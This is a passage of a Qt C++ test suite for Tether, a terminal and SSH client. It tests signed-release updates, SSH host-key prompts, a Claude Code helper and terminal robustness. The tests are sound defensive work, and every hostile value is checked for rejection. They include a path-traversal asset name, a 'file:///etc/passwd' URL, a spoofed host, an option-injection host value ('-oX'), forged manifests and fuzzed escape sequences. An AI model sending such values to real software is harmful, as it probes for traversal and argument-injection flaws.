        QCOMPARE(updater.expectedSize(), qint64(10));
        QCOMPARE(updater.sources().size(), 3);
        // A link written into the list is not followed: the place is fixed.
        QCOMPARE(updater.sources().value(0).toString(), QString("https://tether.example.com/0.5.1/tether-0.5.1-1-x86_64.pkg.tar.zst"));
        QCOMPARE(updater.sources().value(1).host(), QString("api.github.com"));
        QCOMPARE(updater.sources().value(2).host(), QString("github.com"));
        QCOMPARE(updater.releaseUrl(), QString("https://example.com/r"));
        // A list for another release than the one offered, or for one that
        // isn't newer than this Tether, is refused: no going back.
        QVERIFY(!updater.adopt(list, "0.5.2", {}, github, &problem));
        Updater newer("oren1031/tether", "0.5.1");
        newer.setInstallKind("pacman");
        QVERIFY(!newer.adopt(list, "0.5.1", {}, github, &problem));
        QVERIFY(!newer.available());
        // So is a file name that could leave the downloads folder.
        QJsonObject odd = list;
        odd["assets"] = QJsonArray{QJsonObject{{"name", "../tether-0.5.1-1-x86_64.pkg.tar.zst"}, {"size", 10}, {"sha256", sum}}};
        QVERIFY(!updater.adopt(odd, "0.5.1", {}, github, &problem));
        Updater none({}, "0.2.0");
        QVERIFY(!none.configured());
    }

    void updateServerMustBeHttps()
    {
        Updater updater("oren1031/tether", "0.5.4");
        updater.setMirror("https://tether.example.com/");
        QCOMPARE(updater.mirror(), QString("https://tether.example.com"));
        QCOMPARE(updater.mirrorProblem(), QString());
        // Over plain http anyone on the way could answer for the server.
        updater.setMirror("http://tether.example.com");
        QCOMPARE(updater.mirror(), QString());
        QVERIFY(updater.mirrorProblem().contains("https"));
        updater.setMirror("ftp://tether.example.com");
        QCOMPARE(updater.mirror(), QString());
        // This computer itself is how the tests stand in for a server.
        updater.setMirror("http://127.0.0.1:8123");
        QCOMPARE(updater.mirror(), QString("http://127.0.0.1:8123"));
        QCOMPARE(updater.mirrorProblem(), QString());
        updater.setMirror("");
        QCOMPARE(updater.mirrorProblem(), QString());
        QVERIFY(Updater::safeUrl(QUrl("https://github.com/x")));
        QVERIFY(!Updater::safeUrl(QUrl("http://github.com/x")));
        QVERIFY(!Updater::safeUrl(QUrl("file:///etc/passwd")));
        QVERIFY(!Updater::safeUrl(QUrl("http://127.0.0.1.example.com/x")));
    }

    void updatesInstallOnlyWhatTheSignedListNames()
    {
        SignedRelease release;
        if (!release.makeKey())
            QSKIP("ssh-keygen is needed to sign a test release");
        const QByteArray list = release.manifest("9.9.9"), signature = release.sign(list);
        QVERIFY(!signature.isEmpty());

        // A release as it should be: offered, downloaded, and kept.
        {
            WebServer web;
            release.publish(web, "9.9.9", list, signature, release.package);
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, web);
            QCOMPARE(checkedMessage(updater), QString("Tether 9.9.9 is available."));
            QVERIFY(updater.available());
            QCOMPARE(updater.source(), QString("GitHub"));
            updater.download();
            QTRY_COMPARE_WITH_TIMEOUT(updater.state(), QString("ready"), 30000);
            QFile got(updater.downloadedFile());
            QVERIFY(got.open(QIODevice::ReadOnly));
            QCOMPARE(got.readAll(), release.package);
            QCOMPARE(QDir(release.dir.filePath("updates")).entryList(QDir::Files).size(), 1);
            QCOMPARE(updater.installCommand().value("program").toString(), QString("sudo"));
        }
        // The file isn't the one the list names: not kept, nothing to install.
        {
            WebServer web;
            QDir(release.dir.filePath("updates")).removeRecursively();
            release.publish(web, "9.9.9", list, signature, QByteArray(release.package).replace("the", "THE"));
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, web);
            QCOMPARE(checkedMessage(updater), QString("Tether 9.9.9 is available."));
            updater.download();
            QTRY_COMPARE_WITH_TIMEOUT(updater.state(), QString("error"), 30000);
            QVERIFY2(updater.message().contains("checksum"), qPrintable(updater.message()));
            QCOMPARE(updater.downloadedFile(), QString());
            QVERIFY(updater.installCommand().isEmpty());
            QVERIFY(QDir(release.dir.filePath("updates")).entryList(QDir::Files).isEmpty());
        }
        // Longer than the list says: cut off, not kept.
        {
            WebServer web;
            release.publish(web, "9.9.9", list, signature, release.package + "and more");
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, web);
            QCOMPARE(checkedMessage(updater), QString("Tether 9.9.9 is available."));
            updater.download();
            QTRY_COMPARE_WITH_TIMEOUT(updater.state(), QString("error"), 30000);
            QVERIFY(QDir(release.dir.filePath("updates")).entryList(QDir::Files).isEmpty());
        }
        // The list was changed after it was signed.
        {
            WebServer web;
            release.publish(web, "9.9.9", QByteArray(list).replace("\"size\"", "\"size\" "), signature, release.package);
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, web);
            QVERIFY2(checkedMessage(updater).contains("signature isn't Tether's"), qPrintable(updater.message()));
            QCOMPARE(updater.state(), QString("error"));
            QVERIFY(!updater.available());
            updater.download();
            QCOMPARE(updater.state(), QString("error"));
            QVERIFY(!web.asked.contains("/assets/tether-9.9.9-1-x86_64.pkg.tar.zst"));
        }
        // Signed, but with somebody else's key.
        {
            WebServer web;
            QCOMPARE(QProcess::execute("ssh-keygen", {"-q", "-t", "ed25519", "-N", "", "-f", release.dir.filePath("other")}), 0);
            release.publish(web, "9.9.9", list, release.sign(list, release.dir.filePath("other")), release.package);
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, web);
            QVERIFY2(checkedMessage(updater).contains("signature isn't Tether's"), qPrintable(updater.message()));
            QVERIFY(!updater.available());
        }
        // No signature at all, as releases before signing were published.
        {
            WebServer web;
            release.publish(web, "9.9.9", list, QByteArray(), release.package);
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, web);
            QVERIFY2(checkedMessage(updater).contains("without a signature"), qPrintable(updater.message()));
            QVERIFY(!updater.available());
            // A quiet check (the one every few hours) says nothing, and offers nothing.
            updater.check(true);
            QTest::qWait(300);
            QTRY_VERIFY(web.asked.count("/repos/oren1031/tether/releases/latest") >= 2);
            QTest::qWait(200);
            QCOMPARE(updater.state(), QString("idle"));
            QVERIFY(!updater.available());
        }
        // A properly signed list of an older release, offered as the new one.
        {
            WebServer web;
            const QByteArray old = release.manifest("9.9.8");
            release.name = "tether-9.9.8-1-x86_64.pkg.tar.zst";
            release.publish(web, "9.9.9", old, release.sign(old), release.package);
            release.name.clear();
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, web);
            QVERIFY2(checkedMessage(updater).contains("is for Tether 9.9.8, not 9.9.9"), qPrintable(updater.message()));
            QVERIFY(!updater.available());
        }
        // A signed list with no checksum, a bad one, or no size for the file.
        for (const QJsonObject &change : {QJsonObject{{"sha256", QJsonValue()}}, QJsonObject{{"sha256", "abc"}},
                                          QJsonObject{{"size", QJsonValue()}}, QJsonObject{{"size", 0}}}) {
            WebServer web;
            const QByteArray bare = release.manifest("9.9.9", change);
            release.publish(web, "9.9.9", bare, release.sign(bare), release.package);
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, web);
            QVERIFY2(checkedMessage(updater).contains("no checksum or size"), qPrintable(updater.message()));
            QVERIFY(!updater.available());
        }
        // Without ssh-keygen the signature can't be checked, so nothing is offered.
        {
            WebServer web;
            release.publish(web, "9.9.9", list, signature, release.package);
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, web);
            updater.setKeygen({});
            QVERIFY2(checkedMessage(updater).contains("ssh-keygen"), qPrintable(updater.message()));
            QVERIFY(!updater.available());
        }
        // The key built into Tether is not the test's: its releases don't pass.
        {
            WebServer web;
            release.publish(web, "9.9.9", list, signature, release.package);
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, web);
            updater.setPublicKey({});
            QVERIFY2(checkedMessage(updater).contains("signature isn't Tether's"), qPrintable(updater.message()));
        }
    }

    void updatesFromYourOwnServerAreCheckedTheSameWay()
    {
        SignedRelease release;
        if (!release.makeKey())
            QSKIP("ssh-keygen is needed to sign a test release");
        const QByteArray list = release.manifest("9.9.9"), signature = release.sign(list);
        const QString file = "/9.9.9/tether-9.9.9-1-x86_64.pkg.tar.zst";

        // The server has the signed list and the file: GitHub isn't asked.
        {
            WebServer mirror, github;
            mirror.files = {{"/latest.json", list}, {"/latest.json.sig", signature}, {file, release.package}};
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, github);
            updater.setMirror(mirror.url());
            QCOMPARE(checkedMessage(updater), QString("Tether 9.9.9 is available."));
            QCOMPARE(updater.source(), QString("127.0.0.1"));
            updater.download();
            QTRY_COMPARE_WITH_TIMEOUT(updater.state(), QString("ready"), 30000);
            QVERIFY(github.asked.isEmpty());
        }
        // The server's list was tampered with: GitHub's release is used instead.
        {
            WebServer mirror, github;
            const QByteArray forged = QByteArray(list).replace("9.9.9", "9.9.7");
            mirror.files = {{"/latest.json", forged}, {"/latest.json.sig", signature},
                            {"/9.9.7/tether-9.9.7-1-x86_64.pkg.tar.zst", "another program"}};
            release.publish(github, "9.9.9", list, signature, release.package);
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, github);
            updater.setMirror(mirror.url());
            QCOMPARE(checkedMessage(updater), QString("Tether 9.9.9 is available."));
            QCOMPARE(updater.source(), QString("GitHub"));
        }
        // The server has the list without a signature, and GitHub can't be
        // reached: nothing is offered.
        {
            WebServer mirror, github;
            mirror.files = {{"/latest.json", list}, {file, release.package}};
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, github);
            updater.setMirror(mirror.url());
            checkedMessage(updater);
            QCOMPARE(updater.state(), QString("error"));
            QVERIFY(!updater.available());
        }
        // The server's copy of the file is wrong: GitHub's copy of the same
        // release is downloaded, and must match the same signed list.
        {
            WebServer mirror, github;
            QDir(release.dir.filePath("updates")).removeRecursively();
            mirror.files = {{"/latest.json", list}, {"/latest.json.sig", signature}, {file, QByteArray(release.package).replace("the", "THE")}};
            release.publish(github, "9.9.9", list, signature, release.package);
            Updater updater("oren1031/tether", "0.5.4");
            release.pointAt(updater, github);
            updater.setMirror(mirror.url());
            QCOMPARE(checkedMessage(updater), QString("Tether 9.9.9 is available."));
            QCOMPARE(updater.source(), QString("127.0.0.1"));
            updater.download();
            QTRY_COMPARE_WITH_TIMEOUT(updater.state(), QString("ready"), 30000);
            QCOMPARE(updater.source(), QString("GitHub"));
            QFile got(updater.downloadedFile());
            QVERIFY(got.open(QIODevice::ReadOnly));
            QCOMPARE(got.readAll(), release.package);
        }
    }

    void assistantCanUseClaudeCodeOnASubscription()
    {
        // The request isn't an argument, where the process list would show
        // it to every user of the computer; it goes in on standard input.
        const QStringList args = Assistant::claudeCodeArguments();
        QCOMPARE(args[0], QString("-p"));
        QCOMPARE(args[1], QString("--output-format"));
        QVERIFY(!args.join(' ').contains("Session:"));
        {
            QTemporaryDir bin;
            const QString fake = bin.filePath("claude");
            write(fake, QString("#!/bin/sh\necho \"$@\" > '%1'\ncat > '%2'\n"
                                "echo '{\"type\":\"result\",\"subtype\":\"success\",\"is_error\":false,"
                                "\"structured_output\":{\"command\":\"ss -tlnp\",\"explanation\":\"Lists.\",\"risky\":false}}'\n")
                           .arg(bin.filePath("args"), bin.filePath("stdin")).toUtf8());
            QFile::setPermissions(fake, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
            const QByteArray path = qgetenv("PATH"), home = qgetenv("HOME");
            qputenv("PATH", bin.path().toUtf8() + ":" + path);
            Assistant viaCode(bin.filePath("key"));
            qputenv("PATH", path);
            QCOMPARE(viaCode.claudeCode(), fake);
            viaCode.setProvider("claude-code");
            QSignalSpy answered(&viaCode, &Assistant::answered);
            viaCode.ask("list the secret ports", {{"kind", "ssh"}, {"host", "web"}, {"user", "me"}});
            QVERIFY(answered.wait(10000));
            QCOMPARE(answered.first().first().toString(), QString("ss -tlnp"));
            QFile sent(bin.filePath("stdin")), given(bin.filePath("args"));
            QVERIFY(sent.open(QIODevice::ReadOnly) && given.open(QIODevice::ReadOnly));
            const QString onStdin = QString::fromUtf8(sent.readAll()), asArgs = QString::fromUtf8(given.readAll());
            QVERIFY(onStdin.contains("list the secret ports") && onStdin.contains("ssh to me@web"));
            QVERIFY2(!asArgs.contains("secret ports") && !asArgs.contains("me@web"), qPrintable(asArgs));
        }
        QVERIFY(args.contains("--json-schema"));
        // No tools: Claude Code only answers, it never runs anything itself.
        QCOMPARE(args[args.indexOf("--tools") + 1], QString());
        QVERIFY(args.contains("--no-session-persistence"));

        const QJsonObject ok{{"type", "result"}, {"subtype", "success"}, {"is_error", false},
                             {"structured_output", QJsonObject{{"command", "ss -tlnp"}, {"explanation", "Lists."},
                                                               {"risky", false}}}};
        QCOMPARE(Assistant::parseClaudeCode(0, QJsonDocument(ok).toJson(), {})["command"].toString(), QString("ss -tlnp"));
        const QJsonObject bad{{"type", "result"}, {"subtype", "success"}, {"is_error", true}, {"result", "Not logged in"}};
        QCOMPARE(Assistant::parseClaudeCode(1, QJsonDocument(bad).toJson(), {})["error"].toString(), QString("Not logged in"));
        QVERIFY(Assistant::parseClaudeCode(1, "", "Please run /login").value("error").toString().contains("signed in"));

        QTemporaryDir dir;
        Assistant assistant(dir.filePath("key"));
        assistant.setProvider("claude-code");
        QCOMPARE(assistant.route(), assistant.claudeCode().isEmpty() ? QString() : QString("claude-code"));
        assistant.setProvider("nonsense");
        QCOMPARE(assistant.provider(), QString("auto"));
    }

    void forgettingAChangedHostKey()
    {
        QTemporaryDir dir;
        // A stand-in ssh-keygen that records what it was asked, so the real
        // known_hosts isn't touched.
        const QString fake = dir.filePath("ssh-keygen");
        write(fake, QString("#!/bin/sh\necho \"$@\" > '%1'\n").arg(dir.filePath("args")).toUtf8());
        QFile::setPermissions(fake, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        Backend backend(dir.filePath("tether.json"), dir.filePath("ssh_config"), dir.filePath("logs"));
        backend.setTool("ssh", "/usr/bin/ssh");
        backend.setTool("ssh-keygen", fake);
        // ssh-keygen runs in the background; the answer carries the asker's token.
        QSignalSpy forgotten(&backend, &Backend::hostKeyForgotten);
        backend.forgetHostKey({{"kind", "ssh"}, {"name", "x"}, {"host", "web"}, {"port", 2222}}, "pane-7");
        QVERIFY(forgotten.wait(5000));
        QCOMPARE(forgotten.first().at(0).toString(), QString("pane-7"));
        QCOMPARE(forgotten.first().at(1).toString(), QString());
        QFile args(dir.filePath("args"));
        QVERIFY(args.open(QIODevice::ReadOnly));
        QCOMPARE(QString::fromUtf8(args.readAll()).trimmed(), QString("-R [web]:2222"));
        backend.forgetHostKey({{"kind", "ssh"}, {"host", "-oX"}}, "pane-8");
        QVERIFY(forgotten.wait(5000));
        QVERIFY(!forgotten.last().at(1).toString().isEmpty());
        write(fake, "#!/bin/sh\necho 'no such file' >&2\nexit 1\n");
        backend.forgetHostKey({{"kind", "ssh"}, {"name", "x"}, {"host", "web"}}, "pane-9");
        QVERIFY(forgotten.wait(5000));
        QVERIFY(forgotten.last().at(1).toString().contains("no such file"));

#ifdef TETHER_LIBSSH
        write(dir.filePath("known_hosts"), "web ssh-ed25519 AAAA1\n[web]:2222 ssh-ed25519 AAAA2\nother ssh-ed25519 AAAA3\n");
        QVERIFY(SshSession::forgetHost(dir.filePath("known_hosts"), "web", 2222));
        QFile known(dir.filePath("known_hosts"));
        QVERIFY(known.open(QIODevice::ReadOnly));
        const QByteArray left = known.readAll();
        QVERIFY(left.contains("web ssh-ed25519 AAAA1"));
        QVERIFY(!left.contains("AAAA2"));
        QVERIFY(left.contains("other"));

        // The saved keys of a host, as fingerprints to show beside a new one.
        write(dir.filePath("known_hosts"),
              "web ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGlNzf+gXq5FiE2CBcdgvlgMfKFqLNDo4wnYITdFhF2Q\n"
              "[web]:2222,alias ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGlNzf+gXq5FiE2CBcdgvlgMfKFqLNDo4wnYITdFhF2Q\n"
              "other ssh-rsa AAAA\n# web ssh-ed25519 AAAA\n");
        QCOMPARE(SshSession::savedFingerprints(dir.filePath("known_hosts"), "web", 22),
                 QStringList({"SSH-ED25519 SHA256:NcNb/0mRXe5BdwnQOmYb9jlWJ4dmbhFBDB4q6/oRGoM"}));
        QCOMPARE(SshSession::savedFingerprints(dir.filePath("known_hosts"), "web", 2222).size(), 1);
        QVERIFY(SshSession::savedFingerprints(dir.filePath("known_hosts"), "nobody", 22).isEmpty());
#endif
    }

    void hostsUseBuiltInSshWithoutTheProgram()
    {
#ifdef TETHER_LIBSSH
        QTemporaryDir dir;
        Backend backend(dir.filePath("tether.json"), dir.filePath("ssh_config"), dir.filePath("logs"));
        backend.setTool("ssh", "");
        const QVariantMap launch = backend.launch({{"kind", "ssh"}, {"name", "Pi"}, {"host", "pi.local"},
                                                   {"user", "me"}, {"port", 2222}, {"persistent", true}});
        QVERIFY2(!launch.contains("error"), qPrintable(launch.value("error").toString()));
        const QVariantMap ssh = launch["ssh"].toMap();
        QCOMPARE(ssh["host"].toString(), QString("pi.local"));
        QCOMPARE(ssh["port"].toInt(), 2222);
        QCOMPARE(ssh["user"].toString(), QString("me"));
        QVERIFY(ssh["command"].toString().startsWith("tmux new-session -A -s tether-pi "));
        QVERIFY(ssh["knownHosts"].toString().endsWith("/known_hosts"));
        QVERIFY(launch["reconnect"].toBool());
        QVERIFY(backend.launch({{"kind", "ssh"}, {"name", "x"}, {"host", "h"}, {"jumpHost", "b"}}).contains("error"));
#else
        QSKIP("Built without libssh.");
#endif
    }

    void builtInSshLogsInAndRuns()
    {
#if defined(TETHER_LIBSSH) && !defined(Q_OS_WIN)
        const QString sshd = QFileInfo::exists("/usr/bin/sshd") ? "/usr/bin/sshd" : QFileInfo::exists("/usr/sbin/sshd") ? "/usr/sbin/sshd" : QString();
        const QString keygen = QStandardPaths::findExecutable("ssh-keygen");
        if (sshd.isEmpty() || keygen.isEmpty())
            QSKIP("No sshd here to test against.");
        QTemporaryDir dir;
        auto run = [](const QString &program, const QStringList &args) {
            QProcess p;
            p.start(program, args);
            return p.waitForFinished(30000) && p.exitCode() == 0;
        };
        QVERIFY(run(keygen, {"-q", "-t", "ed25519", "-N", "", "-f", dir.filePath("host")}));
        QVERIFY(run(keygen, {"-q", "-t", "ed25519", "-N", "pass phrase", "-f", dir.filePath("client")}));
        QFile::copy(dir.filePath("client.pub"), dir.filePath("authorized_keys"));
        const int port = 20000 + QRandomGenerator::global()->bounded(20000);
        write(dir.filePath("sshd_config"), QString(
            "Port %1\nListenAddress 127.0.0.1\nHostKey %2\nAuthorizedKeysFile %3\nPasswordAuthentication no\n"
            "KbdInteractiveAuthentication no\nUsePAM no\nStrictModes no\nPidFile %4\n")
            .arg(port).arg(dir.filePath("host"), dir.filePath("authorized_keys"), dir.filePath("sshd.pid")).toUtf8());
        QProcess server;
        server.start(sshd, {"-D", "-f", dir.filePath("sshd_config"), "-E", dir.filePath("sshd.log")});
        QVERIFY(server.waitForStarted());
        QTest::qWait(500);
        auto stopServer = qScopeGuard([&] { server.kill(); server.waitForFinished(); });

        QString user = qEnvironmentVariable("USER");
        if (user.isEmpty())
            user = qEnvironmentVariable("LOGNAME");
        const QVariantMap settings{{"host", "127.0.0.1"}, {"port", port}, {"user", user},
                                   {"identityFile", dir.filePath("client")}, {"passphrase", "pass phrase"},
                                   {"knownHosts", dir.filePath("known_hosts")},
                                   {"command", "echo ssh-ok-$((2+3)); exit 5"}};
        TerminalView view;
        view.setSize(QSizeF(900, 400));
        QSignalSpy finished(&view, &TerminalView::finished);
        QVERIFY(view.startSsh(settings));
        // A new host: answer the question in the terminal, as a person would.
        QTRY_VERIFY_WITH_TIMEOUT(view.screenText(10).contains("continue connecting"), 10000);
        view.sendText("yes\r");
        QVERIFY(finished.wait(15000));
        const QString text = view.screenText(20);
        QVERIFY2(text.contains("ssh-ok-5"), qPrintable(text));
        QCOMPARE(finished.first().first().toInt(), 5);

        // Known now: no question the second time.
        TerminalView again;
        again.setSize(QSizeF(900, 400));
        QSignalSpy done(&again, &TerminalView::finished);
        QVERIFY(again.startSsh(settings));
        QVERIFY(done.wait(15000));
        QVERIFY(!again.screenText(20).contains("continue connecting"));
        QVERIFY2(again.screenText(20).contains("ssh-ok-5"), qPrintable(again.screenText(20)));

        // Closing a tab on a running shell is immediate: it doesn't wait
        // for an exit status that a shell still running never sends.
        {
            QVariantMap shell = settings;
            shell.remove("command");
            auto *live = new TerminalView;
            live->setSize(QSizeF(900, 400));
            QVERIFY(live->startSsh(shell));
            QTest::qWait(1500);
            live->sendText("echo live-$((40+2))\r");
            QTRY_VERIFY2_WITH_TIMEOUT(live->screenText(30).contains("live-42"), qPrintable(live->screenText(30)), 10000);
            QElapsedTimer closing;
            closing.start();
            delete live;
            QVERIFY2(closing.elapsed() < 1000, qPrintable(QString("closing took %1 ms").arg(closing.elapsed())));
            // The connection's thread ends and cleans up on its own.
            QTest::qWait(1500);
        }

        // A passphrase typed on a phone keyboard: composing text with a
        // correction, a space, and stars for each character.
        {
            QVariantMap asking = settings;
            asking.remove("passphrase");
            TerminalView phone;
            // Narrow, like a phone: the prompt and the stars wrap.
            phone.setSize(QSizeF(380, 400));
            QSignalSpy ended(&phone, &TerminalView::finished);
            QVERIFY(phone.startSsh(asking));
            QTRY_VERIFY_WITH_TIMEOUT(phone.screenText(10).contains("Enter passphrase"), 10000);
            QTRY_VERIFY_WITH_TIMEOUT(phone.secretInput(), 2000);
            auto compose = [&](const QString &preedit, const QString &commit = {}) {
                QInputMethodEvent event(preedit, {});
                if (!commit.isNull())
                    event.setCommitString(commit);
                QCoreApplication::sendEvent(&phone, &event);
            };
            compose("p"); compose("pa"); compose("pas"); compose("pass");
            compose("", "pass ");
            compose("phr"); compose("phrr"); compose("phr"); compose("phrase");
            compose("", "phrase");
            // The prompt and stars may wrap onto two lines, depending on the font.
            QTRY_VERIFY2_WITH_TIMEOUT(phone.screenText(10).remove('\n').contains("***********"),
                                      qPrintable(phone.screenText(10)), 3000);
            QVERIFY(!phone.screenText(10).contains("pass phrase"));
            phone.sendKey("enter");
            QVERIFY(ended.wait(15000));
            QCOMPARE(ended.first().first().toInt(), 5);
            QVERIFY(!phone.secretInput());
        }

        // The server gets a new key: the question says so; turning it down
        // ends without a reconnect (254), trusting it replaces the old key.
        server.kill();
        server.waitForFinished();
        QFile::remove(dir.filePath("host"));
        QFile::remove(dir.filePath("host.pub"));
        QVERIFY(run(keygen, {"-q", "-t", "ed25519", "-N", "", "-f", dir.filePath("host")}));
        server.start(sshd, {"-D", "-f", dir.filePath("sshd_config"), "-E", dir.filePath("sshd.log")});
        QVERIFY(server.waitForStarted());
        QTest::qWait(500);
        // A changed key can't be agreed to by reflex: "yes" and Enter are
        // refused, the dialog's no is no, and only the host's name, typed
        // out (or the dialog, which asks for the same), replaces the key.
        const QStringList answers{"yes", "", "dialog-no", "127.0.0.1", };
        for (const QString &answer : answers) {
            TerminalView changed;
            changed.setSize(QSizeF(900, 400));
            QSignalSpy question(&changed, &TerminalView::hostKeyQuestion);
            QSignalSpy ended(&changed, &TerminalView::finished);
            QVERIFY(changed.startSsh(settings));
            QVERIFY(question.wait(10000));
            QVERIFY(question.first().at(3).toBool()); // changed
            // The key saved before, to show beside the new one.
            const QStringList old = question.first().at(4).toStringList();
            QCOMPARE(old.size(), 1);
            QVERIFY2(old.first().startsWith("SSH-ED25519 SHA256:"), qPrintable(old.first()));
            QVERIFY(!old.first().endsWith(question.first().at(2).toString()));
            QTRY_VERIFY_WITH_TIMEOUT(changed.screenText(30).contains("type the host's name"), 5000);
            if (answer == "dialog-no")
                changed.answerHostKey(false);
            else
                changed.sendText(answer + "\r");
            QVERIFY(ended.wait(15000));
            if (answer != "127.0.0.1") {
                QCOMPARE(ended.first().first().toInt(), 254);
                QVERIFY(changed.screenText(30).contains("Host key verification failed"));
            } else {
                QVERIFY2(changed.screenText(30).contains("ssh-ok-5"), qPrintable(changed.screenText(30)));
            }
        }
        // And from then on the new key is simply known.
        TerminalView after;
        after.setSize(QSizeF(900, 400));
        QSignalSpy afterDone(&after, &TerminalView::finished);
        QSignalSpy afterQuestion(&after, &TerminalView::hostKeyQuestion);
        QVERIFY(after.startSsh(settings));
        QVERIFY(afterDone.wait(15000));
        QCOMPARE(afterQuestion.count(), 0);
        QCOMPARE(afterDone.first().first().toInt(), 5);
#else
        QSKIP("Built without libssh.");
#endif
    }

    void snippetPayloadPressesEnter()
    {
        QCOMPARE(Backend::snippetPayload({{"text", "cd /tmp\r\nls"}, {"run", true}}), QString("cd /tmp\rls\r"));
        QCOMPARE(Backend::snippetPayload({{"text", "partial "}, {"run", false}}), QString("partial "));
        QCOMPARE(Backend::snippetPayload({{"text", "ls\n"}, {"run", true}}), QString("ls\r"));
    }

    void sshConfigHosts()
    {
        QTemporaryDir dir;
        QDir(dir.path()).mkpath("conf.d");
        write(dir.filePath("config"),
              "# comment\nHost web db\n  HostName 10.0.0.5\n  User admin\n  Port 2200\n"
              "Host *.internal !skip\n  User x\nInclude conf.d/*.conf\nHost=router\n");
        write(dir.filePath("conf.d/a.conf"), "Host nas\n  HostName nas.lan\n");
        const QVariantList hosts = Backend::parseSshConfig(dir.filePath("config"));
        QStringList names, details;
        for (const QVariant &h : hosts) {
            names << h.toMap()["name"].toString();
            details << h.toMap()["detail"].toString();
        }
        QCOMPARE(names, QStringList({"web", "db", "nas", "router"}));
        QCOMPARE(details[0], QString("admin@10.0.0.5:2200"));
        QCOMPARE(details[2], QString("nas.lan"));
    }

    void serialDevicesAreFound()
    {
        QTemporaryDir dir;
        for (const char *name : {"ttyUSB10", "ttyUSB2", "ttyACM0", "tty0", "ttyS0"})
            write(dir.filePath(QString::fromLatin1(name)), "");
        QDir(dir.path()).mkpath("serial/by-id");
        QVERIFY(QFile::link("../../ttyUSB2", dir.filePath("serial/by-id/usb-FTDI_FT232R_USB_UART_A5-if00-port0")));

        SerialPorts ports(dir.path(), 0);
        QStringList paths;
        for (const QVariant &d : ports.devices())
            paths << QFileInfo(d.toMap()["path"].toString()).fileName();
        QCOMPARE(paths, QStringList({"ttyACM0", "ttyUSB2", "ttyUSB10"}));
        const QVariantMap ftdi = ports.devices()[1].toMap();
        QCOMPARE(ftdi["label"].toString(), QString("FTDI FT232R USB UART A5"));
        QVERIFY(ftdi["stablePath"].toString().endsWith("by-id/usb-FTDI_FT232R_USB_UART_A5-if00-port0"));
        QVERIFY(ftdi["accessible"].toBool());

        QFile::setPermissions(dir.filePath("ttyACM0"), QFileDevice::Permissions());
        ports.refresh();
        QVERIFY(!ports.devices()[0].toMap()["accessible"].toBool());
        QVERIFY(ports.devices()[0].toMap()["problem"].toString().contains("No permission"));
        QVERIFY(SerialPorts::problem(dir.filePath("gone")).contains("not connected"));
    }

    void terminalColorsFollowTheTheme()
    {
        QTemporaryDir dir;
        QDir(dir.path()).mkpath("theme");
        write(dir.filePath("theme/colors.toml"),
              "accent = \"#112233\"\nbackground = \"#000000\"\nforeground = \"#ffffff\"\nred = \"#ff0000\"\n"
              "bright_red = \"#ff8080\"\nmuted = \"#7a7a7a\"\ngreen = \"#00ff00\"\n");

        Theme theme(dir.path());
        QVERIFY(theme.hasOmarchy());
        QCOMPARE(theme.terminalBackground(), QString("#000000"));
        const QVariantList palette = theme.schemeColors("omarchy").value("palette").toList();
        QCOMPARE(palette.size(), 16);
        QCOMPARE(palette[0].toString(), QString("#000000"));  // black is the background
        QCOMPARE(palette[1].toString(), QString("#ff0000"));
        QCOMPARE(palette[9].toString(), QString("#ff8080"));
        QCOMPARE(palette[8].toString(), QString("#7a7a7a"));  // bright black is muted
        QCOMPARE(palette[10].toString(), QString("#00ff00")); // missing brights use the normal color
        QCOMPARE(palette[7].toString(), QString("#ffffff"));
    }

    // Servers send whatever they like; the terminal must take any bytes
    // without crashing (and under the sanitizers, without misusing memory).
    void terminalSurvivesRandomOutput()
    {
        TerminalView view;
        view.setSize(QSizeF(640, 300));
        QRandomGenerator random(20261109); // the same bytes on every run
        const QList<QByteArray> pieces{"\x1b[", "\x1b]", "\x1b[?1049h", "\x1b[?1049l", "\x1b[2J", "\x1b[999;999H", "\x1b[38;2;", "\x1bP",
                                       "\x1b\\", "\x07", "\x9b", "\x90", "\xff\xfe", "\xe2\x82", "\x1b[1;1;1;1;1;1;1;1;1;1;1;1;1;1;1;1;1;1;1m",
                                       "\x1b]52;c;AAAA\x07", "\x1b[2000000000C", "\x1b[5000S", "\x1b[@", "\x1b[3000M", "\x1b#8", "\x1b(0"};
        for (int round = 0; round < 400; ++round) {
            QByteArray data;
            const int length = 1 + int(random.bounded(2048));
            while (data.size() < length) {
                if (random.bounded(3) == 0) {
                    data += pieces.at(int(random.bounded(uint(pieces.size()))));
                } else {
                    data += char(random.bounded(256));
                }
            }
            view.feed(data);
            if (round % 50 == 0)
                view.setSize(QSizeF(100 + random.bounded(700), 60 + random.bounded(400)));
            // Reading the screen back walks every cell.
            QVERIFY(view.screenText(view.rows()).size() >= 0);
            QVERIFY(view.lineText(view.scrollbackLines()).size() >= 0);
        }
        view.feed("\x1b" "c\x1b[2J\x1b[Hstill works"); // reset, then plain text
        QVERIFY(view.screenText(view.rows()).contains("still works"));
    }

    void terminalKeepsTheScreenAndHistory()
    {
        TerminalView view;
        view.setSize(QSizeF(800, 400));
        const int rows = view.rows();
        QVERIFY(rows > 5);
        view.feed("hello \x1b[1;31mred\x1b[0m world\r\nsecond line");
        const int first = view.scrollbackLines();
        QCOMPARE(view.lineText(first), QString("hello red world"));
        QCOMPARE(view.lineText(first + 1), QString("second line"));

        // Enough lines to scroll pushes the first ones into the history.
        QByteArray lots;
        for (int i = 0; i < rows + 10; ++i)
            lots += "line " + QByteArray::number(i) + "\r\n";
        view.feed(lots);
        QVERIFY(view.scrollbackLines() >= 10);
        QCOMPARE(view.lineText(0), QString("hello red world"));
